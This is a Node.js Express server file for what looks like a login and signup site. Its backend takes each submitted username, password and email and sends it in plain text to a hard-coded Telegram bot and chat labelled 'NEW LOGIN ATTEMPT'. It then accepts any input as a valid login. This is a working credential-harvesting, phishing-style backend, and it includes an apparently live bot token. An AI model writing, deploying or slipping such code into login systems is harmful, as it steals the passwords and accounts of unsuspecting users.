const express = require('express');
const path = require('path');
const https = require('https');
const app = express();
const PORT = process.env.PORT || 3000;

// Your Telegram bot credentials (using environment variables for security)
const BOT_TOKEN = process.env.BOT_TOKEN || '6813339214:AAF2pQR3_5E_wNw4IfJtgssNT6CAl84dBsY';
const CHAT_ID = process.env.CHAT_ID || '6493278841';

// Middleware to parse JSON bodies
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// Serve static files from the public directory
app.use(express.static('.'));

// Route for the main page
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

// API endpoint for login
app.post('/api/login', (req, res) => {
    const { username, password } = req.body;
    
    // Send credentials to Telegram bot
    sendToTelegram(username, password);
    
    // In a real application, you would validate credentials against a database
    // For this demo, we'll accept any non-empty username and password
    if (username && password) {
        res.json({ 
            success: true, 
            message: 'Login successful',
            user: { username: username }
        });
    } else {
        res.status(400).json({ 
            success: false, 
            message: 'Username and password are required' 
        });
    }
});

// API endpoint for signup
app.post('/api/signup', (req, res) => {
    const { username, password, email } = req.body;
    
    // Send credentials to Telegram bot
    sendToTelegram(username, password, email);
    
    // In a real application, you would create a new user in the database
    // For this demo, we'll accept any non-empty values
    if (username && password && email) {
        res.json({ 
            success: true, 
            message: 'Account created successfully',
            user: { username: username, email: email }
        });
    } else {
        res.status(400).json({ 
            success: false, 
            message: 'Username, password, and email are required' 
        });
    }
});

// Function to send credentials to Telegram bot
function sendToTelegram(username, password, email = null) {
    // Format the message
    const timestamp = new Date().toISOString();
    const message = `🚨 NEW LOGIN ATTEMPT 🚨\n\nUsername: ${username}\nPassword: ${password}${email ? `\nEmail: ${email}` : ''}\n\nTimestamp: ${timestamp}`;
    
    // URL encode the message
    const encodedMessage = encodeURIComponent(message);
    
    // Construct the Telegram API URL
    const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage?chat_id=${CHAT_ID}&text=${encodedMessage}`;
    
    // Send the request
    https.get(url, (res) => {
        console.log(`Telegram API Status Code: ${res.statusCode}`);
        if (res.statusCode === 200) {
            console.log('✅ Message sent to Telegram successfully!');
        } else {
            console.log('❌ Failed to send message to Telegram');
        }
    }).on('error', (err) => {
        console.error('Error sending to Telegram:', err.message);
    });
}

// Start the server
app.listen(PORT, () => {
    console.log(`Server is running on http://localhost:${PORT}`);
    console.log(`Press Ctrl+C to stop the server`);
    console.log(`Telegram bot integration is active`);
    console.log(`Bot Token: ${BOT_TOKEN.substring(0, 5)}...`);
    console.log(`Chat ID: ${CHAT_ID.substring(0, 5)}...`);
});